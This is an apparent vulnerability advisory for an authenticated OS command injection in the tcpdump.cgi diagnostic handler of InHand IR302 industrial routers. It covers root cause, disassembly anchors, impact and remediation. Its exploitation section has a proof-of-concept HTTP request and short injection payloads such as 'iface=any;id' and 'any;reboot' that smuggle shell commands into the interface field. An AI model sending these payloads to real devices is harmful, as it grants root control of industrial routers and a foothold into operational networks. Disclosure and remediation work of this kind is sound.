# InHand Networks IR302 InRouter OS Command Injection (tcpdump.cgi)

## Information

| Field | Value |
|---|---|
| CVE ID | *(pending assignment)* 
| Vendor | InHand Networks |
| **Reporter**| @DavCloudz (Zhang Yun) |
| Product | IR302 (InRouter3XX industrial cellular router series) |
| Component | `usr/sbin/httpd` (web management daemon) |
| Affected version | 3.5.63 (verified) and earlier 3.5.x releases |
| Patched version | *(unknown at time of writing)* |
| Weakness | CWE-78: Improper Neutralization of Special Elements used in an OS Command |
| CVSS 3.1 | **8.8 High** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H` |
| Attack vector | Network (web management interface) |
| Authentication | Required (low privilege; authenticated web session) |


---

## 1. Summary

The `httpd` web-management daemon of InHand Networks IR302 (InRouter3XX) industrial routers is vulnerable to **OS command injection** in the `tcpdump.cgi` diagnostic handler. The `iface` (interface) request parameter is validated only by a `strncmp(iface, "any", 3)` call that checks the first three characters, and is then interpolated into the shell command line

```
tcpdump -i %s -s0 -c %d %s -w %s
```

which is executed with `system()` (i.e. `/bin/sh -c`). An authenticated, low-privilege attacker who can reach the web management interface can therefore execute arbitrary OS commands with the privileges of the `httpd` process (root) by supplying a value such as `any;<command>`.

---

## 2. Affected Product

- **Vendor:** InHand Networks
- **Product:** IR302 / InRouter3XX (also likely affects the shared codebase of other InRouter devices: IR305, IR315, IR615)
- **Firmware:** `InRouter3XX-V3.5.63.bin` (build 2023-04-13) and earlier 3.5.x
- **Binary:** `usr/sbin/httpd` (ELF 32-bit MIPS little-endian, uClibc)

---

## 3. Vulnerability Details

### 3.1 Root cause

The `tcpdump.cgi` handler (dispatched from the CGI table at `0x47F798`) processes the "capture" action. The interface parameter is read with `webcgi_get("iface")` and, unlike the `option` parameter (which is checked by `check_tcpdump` and `is_valid_option_str`), it is **not** passed through any allow-list or metacharacter filter.

The only validation is a three-character prefix comparison:

```c
iface = webcgi_get("iface");          // user controlled
if (iface == NULL) return;
if (strncmp(iface, "any", 3) != 0) {  // only checks first 3 bytes
    /* alternate path: get_iface_system_name() */
    ...
}
strlcpy(buf, iface, 16);              // truncated to 15 bytes
...
snprintf(cmd, 0x100,
         "tcpdump -i %s -s0 -c %d %s -w %s",
         iface, count, option, "/tmp/tcpdump.pcap");
fork();
/* child: */ system(cmd);             // -> /bin/sh -c "..."
```

### 3.2 Disassembly anchors (MIPS32 LE, base 0x400000)

| Step | Address | Detail |
|---|---|---|
| Fetch `iface` | `0x4181A4` | `webcgi_get("iface")` |
| Weak check | `0x4181C0` | `strncmp(iface, "any", 3)` |
| Copy | `0x4181D8` | `strlcpy(buf, iface, 0x10)` (16 bytes) |
| Command build | `0x4182A0` | `snprintf("tcpdump -i %s -s0 -c %d %s -w %s", …)` |
| Execute | `0x418448` | `system(cmd)` in forked child |

---

## 4. Exploitation

### 4.1 Proof of Concept (conceptual)

```http
POST /tcpdump.cgi HTTP/1.1
Host: <device-ip>
Cookie: web_session=<valid-session>
Content-Type: application/x-www-form-urlencoded

action=capture&iface=any;id&count=10&option=
```

The resulting command executed by `/bin/sh -c` is:

```
tcpdump -i any;id -s0 -c 10  -w /tmp/tcpdump.pcap
```

which runs `tcpdump -i any` followed by the injected command `id`.

Other payload forms (all pass the 3-byte `strncmp` check):

```
iface=any;reboot
iface=any$(id)
iface=any|id
```

### 4.2 Constraint

`strlcpy(..., 16)` truncates the `iface` value to 15 bytes, so the injected command following the mandatory `any` prefix is limited to roughly **11 characters**. This restricts payloads to short commands (`id`, `reboot`, `sh`, `ls`, …) or command substitution such as `any$(id)`, but does not prevent remote code execution.

---

## 5. Impact

Successful exploitation yields **remote code execution with root privileges** (the web daemon runs as root). An attacker can:

- execute arbitrary system commands,
- read/modify configuration (VPN/IPsec/ZeroTier/WireGuard secrets, credentials),
- install a persistent backdoor,
- pivot into the industrial/OT network.

---

## 6. Distinction from existing CVEs

This is a **distinct sink** from previously published InHand IR302 advisories:

| CVE | Sink | Different? |
|---|---|---|
| CVE-2022-24910 | `parse_ping_result` stack buffer overflow | Yes — result parser, not command construction |
| CVE-2022-26085 | `wlscan_ASP` command injection | Yes — wireless scan handler |
| CVE-2022-26042 / 25995 / 26002 / 26007 / 28689 | console `inhand`/`factory`/`support`, `daretools` binary | Yes — separate debug CLI |
| CVE-2026-38702 | Admin Access feature command injection | Yes — different handler |
| CVE-2026-38703/38704/38707 | ZeroTier / WireGuard / IPsec | Yes — VPN features |

---

## 7. Remediation

1. Replace the 3-byte `strncmp` allow-check with a strict allow-list of interface names (e.g., fixed enumeration: `any`, `br-lan`, `eth0`, …) validated with an exact `strcmp`.
2. Do not pass untrusted parameters through `system()`; use `fork()` + `execve()` with an argument vector (no shell).
3. Enforce authentication on the diagnostic CGI and restrict the management interface to trusted networks.

---

## 8. Disclosure / Credits

- **Reported by:** *@DavCloudz (Zhang Yun)*
- **Date:** *(2026.12.4)*

---

## 9. References

- [InHand PSA-2026-05 (vendor advisory)](https://www.inhand.com/wp-content/uploads/InHand-PSA-2026-05_EN.pdf)
- [CVE-2022-24910 — parse_ping_result buffer overflow](https://www.cve.org/CVERecord?id=CVE-2022-24910)
- [TALOS-2022-1478 — daretools command injection](https://www.talosintelligence.com/vulnerability_reports/TALOS-2022-1478)

---

*Note: The static analysis above is complete and self-consistent. Authentication requirement (PR:L) and the 11-byte payload constraint should be confirmed by dynamic testing (e.g., qemu-mipsel) before final publication; the CVSS score is preliminary.*

